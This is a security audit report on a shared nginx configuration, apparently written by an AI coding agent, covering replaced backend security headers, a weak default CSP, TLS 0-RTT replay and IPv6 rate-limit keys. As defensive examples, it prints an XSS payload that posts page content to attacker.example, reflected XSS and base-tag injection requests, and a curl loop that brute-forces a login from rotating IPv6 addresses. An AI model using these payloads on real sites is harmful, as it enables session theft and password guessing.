# Security audit

Audit of this configuration: `nginx.conf`, `nginx.conf-debian-extras`, `nginx.conf-freebsd15` and the README. These files hold no `server` block, so the review looked at what they impose on every site that runs with them. Where a finding depends on how nginx behaves, it was checked against the source code of nginx and OpenSSL. It was then tested on nginx 1.30 (FreeBSD, `nginx-full` with headers-more), on a throwaway instance bound to the loopback, before and after the change.

This report lists the findings that are fixed. Line numbers point to `nginx.conf` as it is now. `nginx.conf-debian-extras` is the same file, and `nginx.conf-freebsd15` has the same blocks.

## How this audit was done

- **AI**: Claude Opus 5.5 (`claude-opus-5-5`, by Anthropic), working in Claude Code as a single agent. The repository owner set the scope and the rules, and decided what to fix and what to leave open.
- **Effort level** (the Claude Code reasoning effort setting), by pass:

| Pass | When | Effort |
|---|---|---|
| First pass: full static review of the repository | before 30 November 2026 | medium |
| Checks on the running systems, first fixes | 30 November to 3 December (midday) | medium |
| Second, deeper pass; fixes, live checks and this report | 3 December 2026 | max |

- **Method**:
  1. Read the whole repository before drawing any conclusion, one repository at a time.
  2. Keep only findings that are verified, or plausible with a precise scenario. No generic best practice without a shown impact.
  3. For each finding: file and line, severity (critical, high, medium, low), a concrete attack (payload or request where it applies) and the smallest fix.
  4. Where a finding depends on parsing or runtime behaviour, check it against the upstream source code, then reproduce it in a sandbox.
  5. On production systems, use only harmless requests and test files. No exploit was run against them.
  6. Apply the smallest fix and check it before and after. Only fixed findings are published here.

## Summary

| ID | Severity | Finding | Fix |
|---|---|---|---|
| [H1](#h1--the-proxy-replaced-the-stricter-security-headers-of-the-backend) | High | The proxy replaced the stricter security headers of the backend | `ad81281` |
| [M1](#m1--the-default-csp-did-not-stop-xss-and-carried-a-stray-always) | Medium | The default CSP did not stop XSS, and carried a stray `always` | `ad81281` |
| [M2](#m2--tls-13-0-rtt-was-on-for-every-site-with-no-replay-protection) | Medium | TLS 1.3 0-RTT was on for every site, with no replay protection | `ad81281` |
| [L1](#l1--ipv6-clients-were-rate-limited-per-address-not-per-64) | Low | IPv6 clients were rate-limited per address, not per /64 | `ad81281`, `9c0cf12` |

---

## H1 – The proxy replaced the stricter security headers of the backend

- **Where**: the `more_set_headers` lines of the `http` block (`nginx.conf:67-81` now)
- **Severity**: high

`more_set_headers` replaces any header of the same name in the response, including one that a backend sends through `proxy_pass` or `fastcgi_pass`. These lines were set at the `http` level. So the fixed CSP, `X-Frame-Options` and `Referrer-Policy` of this file overwrote those of every application behind the proxy. For example:

- Nextcloud sends a nonce-based CSP (`default-src 'none'`, `script-src 'nonce-…' 'strict-dynamic'`).
- Passbolt sends `script-src 'self'`.

Both lost their own policy and got the loose default of [M1](#m1--the-default-csp-did-not-stop-xss-and-carried-a-stray-always) instead.

**Attack**: a stored HTML injection in an application behind the proxy, such as a comment or a file name that the application fails to escape. The application's own CSP would have kept it from running. With the replaced CSP it runs in the application's origin, with the victim's session. It can read what the victim sees, CSRF token included, and send it to any HTTPS host:

```html
<img src=x onerror="fetch('https://attacker.example/c',{method:'POST',body:document.documentElement.innerHTML})">
```

**Fix**: the three headers go through a `map` on `$upstream_http_*`. A value sent by the backend is kept, and the default of this file only fills the gap.

**Check on the test instance**: the backend sends its own CSP, `X-Frame-Options: DENY` and `Referrer-Policy: no-referrer`.

| | CSP that reaches the browser |
|---|---|
| Before (the CSP line as it was) | `default-src https: data: 'unsafe-inline' 'unsafe-eval' always` |
| After | `default-src 'none'; script-src 'nonce-r4nd0m' 'strict-dynamic'; base-uri 'none'`: the backend's own, with `DENY` and `no-referrer` kept as well |

A response that comes without these headers still gets the defaults: the CSP of M1, `SAMEORIGIN` and `strict-origin-when-cross-origin`.

---

## M1 – The default CSP did not stop XSS, and carried a stray always

- **Where**: the default CSP (`nginx.conf:68` now)
- **Severity**: medium

The default was `default-src https: data: 'unsafe-inline' 'unsafe-eval' always`. It allowed:

- inline scripts and event handlers;
- `eval`;
- scripts from any HTTPS origin;
- `data:` URIs.

`always` is an argument of `add_header` that had been copied into the value. It was sent as is, as the check of H1 shows, and browsers read it as a host source named `always`. `base-uri` was missing, and `base-uri` does not fall back to `default-src`.

**Attack**: a reflected XSS on a site served with this file runs despite the CSP:

```
GET /search?q="><script src=https://attacker.example/x.js></script>
GET /search?q=<base href="https://attacker.example/">
```

Header scanners still gave the site a good grade, so the CSP looked like a protection it was not.

**Fix**: a strict default, to loosen per site where needed:

```
default-src 'self'; img-src 'self' data: https:; style-src 'self' 'unsafe-inline'; object-src 'none'; base-uri 'self'; frame-ancestors 'self'; upgrade-insecure-requests
```

It blocks inline scripts, scripts from other origins, `<base>` pointing to another origin, and plugins. Since the fix of H1, it only applies to responses whose backend sends no CSP. A site that loads scripts from another origin and sends no CSP of its own must now send one.

**Check on the test instance**: a response whose backend sends no CSP carries this default, without `always`.

---

## M2 – TLS 1.3 0-RTT was on for every site, with no replay protection

- **Where**: `ssl_early_data` (`nginx.conf:141` now)
- **Severity**: medium

`ssl_early_data on` accepted requests sent as TLS 1.3 early data (0-RTT). Anyone on the network path can replay them:

- nginx turns off OpenSSL's own replay protection (`SSL_OP_NO_ANTI_REPLAY` in `ngx_ssl_create()`), so a session can be resumed with early data more than once.
- OpenSSL only refuses early data when the ticket age is off by more than 10 seconds. A replay sent within seconds of the original is accepted, as many times as the attacker likes.

nginx leaves the decision to the backend, through the `Early-Data` header that this file set with `proxy_set_header` at the `http` level. That header rarely arrived:

1. `proxy_set_header` is inherited from the `http` level only when the `server` or `location` sets none of its own. Almost every proxied site sets at least `proxy_set_header Host $host;`, and then sends no `Early-Data`.
2. Nothing passed it to `fastcgi_pass` (PHP-FPM).
3. Common applications do not answer `425 Too Early` anyway.

**Attack**: an attacker on the same network as a client, a shared Wi-Fi for example, records the first flight of a resumed TLS session that carries a request as early data. They send it again many times within a few seconds. Each copy reaches the backend as a new request. A request with a side effect runs as many times: a GET that triggers an action, or a POST that a non-browser client sends as early data.

**Fix**: `ssl_early_data off`, and the `Early-Data` line is gone from the `http` level. The comment explains how to enable 0-RTT for one idempotent site, repeating `proxy_set_header Early-Data $ssl_early_data;` in every `location` that sets headers.

---

## L1 – IPv6 clients were rate-limited per address, not per /64

- **Where**: the `$limit_key` map and the `limit_conn_zone` / `limit_req_zone` lines (`nginx.conf:149-165` now)
- **Severity**: low, for sites reachable over IPv6

The connection and request limits were keyed on `$binary_remote_addr`, which for IPv6 is the full /128. A client that holds a /64 (any IPv6 home connection) can use a new source address for each request and never reach a limit.

**Attack**:

```sh
for i in $(seq 1 100000); do
  curl -s --interface 2001:db8:1:2::$i https://site.example/login -d 'user=admin&pass=...'
done
```

No request is limited.

**Fix**, in two steps:

1. `ad81281` keyed the limits on the /64 for IPv6, and added a `login` zone (30 requests per minute) for authentication pages.
2. That first /64 key matched four non-empty groups before a `:`. nginx writes `$remote_addr` compressed, with the longest run of zero groups as `::`. When the `::` falls within the first four groups, the regex failed, and the key fell back to the full address. A client could choose such addresses in two cases:
   - a /64 whose fourth group is zero: `2001:db8:abcd:0:0:x:y:z` is written `2001:db8:abcd::x:y:z`, which leaves 2^48 addresses with a key each;
   - a /64 with two zero groups in its prefix: every address of `2001:db8:0:0::/64` is written compressed.

   `9c0cf12` rebuilds the /64 from the groups left before `::`. When `::` comes right after the first group, the key is wider than a /64, never finer. IPv4-mapped addresses keep their own key.

**Check**:

- A simulation with Python's `ipaddress` module, which compresses as nginx does. It covers 20,000 random /64s, many with zero groups in the prefix, and 12 addresses in each, with zero groups in the interface ID too: 240,000 addresses in all.
  - No address gets a key of its own.
  - No two /64s share an exact key.
  - 1,258 /64s get two keys, because `::` follows the first group for some of their addresses: their own key and a wider one. Every other /64 gets one key.
- On the test instance, with `$remote_addr` set from `X-Real-IP` (realip module) and the map of `nginx.conf-freebsd15`:

| `$remote_addr` | Key |
|---|---|
| `2001:db8:abcd::1:2:3` | `2001:db8:abcd:0` |
| `2001:db8:abcd:0:1::` | `2001:db8:abcd:0` |
| `2001:db8:abcd:0:ffff:1:2:3` | `2001:db8:abcd:0` |
| `2001:db8::1:2:3:4` | `2001:db8:0:0` |
| `2001:db8::1` | `2001:db8:0:0` |
| `2001:0:0:4b8::1` | `2001:0:0:4b8` |
| `2001::4b8:1:2:3:4` | `v6-2001` (wider than its /64) |
| `2a01:cb00:1:2:3:4:5:6` | `2a01:cb00:1:2` |
| `203.0.113.5`, `::ffff:203.0.113.5` | the binary address, as before |

Before `9c0cf12`, `2001:db8:abcd::1:2:3`, `2001:db8::1:2:3:4`, `2001:db8::1` and `2001::4b8:1:2:3:4` each got a key of their own.

A /64 key has a cost: clients that share a /64 also share the limits. Examples are a public Wi-Fi or a company network that uses SLAAC. Size `limit_conn` with that in mind.

---

## Correction: gzip_proxied

`ad81281` also restricted `gzip_proxied`, on the belief that this reduced BREACH exposure. It did not. `gzip_proxied` only applies to requests that carry a `Via` header, which means they came through another proxy. For a browser that connects directly, compression is the same with any value. `f3b829c` restores `gzip_proxied any`.
